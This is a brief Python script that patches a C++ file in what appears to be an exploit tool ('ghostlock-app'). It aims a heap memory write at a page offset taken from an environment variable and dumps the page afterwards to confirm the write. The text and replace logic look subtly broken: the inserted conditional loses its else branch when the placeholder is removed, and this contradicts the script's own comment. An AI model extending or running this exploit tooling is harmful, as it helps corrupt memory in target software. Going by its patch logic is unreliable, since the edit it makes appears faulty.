p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

# 1) page-relative target for the arm
anchor = "            const uint64_t child_target ="
assert anchor in s
add = nl.join([
    "            const uint64_t child_target =",
    "                    std::getenv(\"GLK_TARGET_PAGE_OFF\") != nullptr",
    "                        ? static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.base) +",
    "                                  env_off(\"GLK_TARGET_PAGE_OFF\", 0xE60ULL)",
])
# replace only the first occurrence (the const declaration) then drop the old one
s = s.replace(anchor, add + nl + "                    : PLACEHOLDER_START", 1)
# remove the placeholder marker and let the original chain follow
s = s.replace(nl + "                    : PLACEHOLDER_START" + nl, nl, 1)

# 2) dump the page after the attempt loop so the write can be read back
anchor2 = "        calls = calls_total;"
assert anchor2 in s
add2 = nl.join([
    "        if (std::getenv(\"GLK_VERIFY_PAGE\") != nullptr) {",
    "            support::dump_payload_windows(\"page-after\");",
    "        }",
    anchor2,
])
s = s.replace(anchor2, add2, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("page-relative target + post-run dump wired")
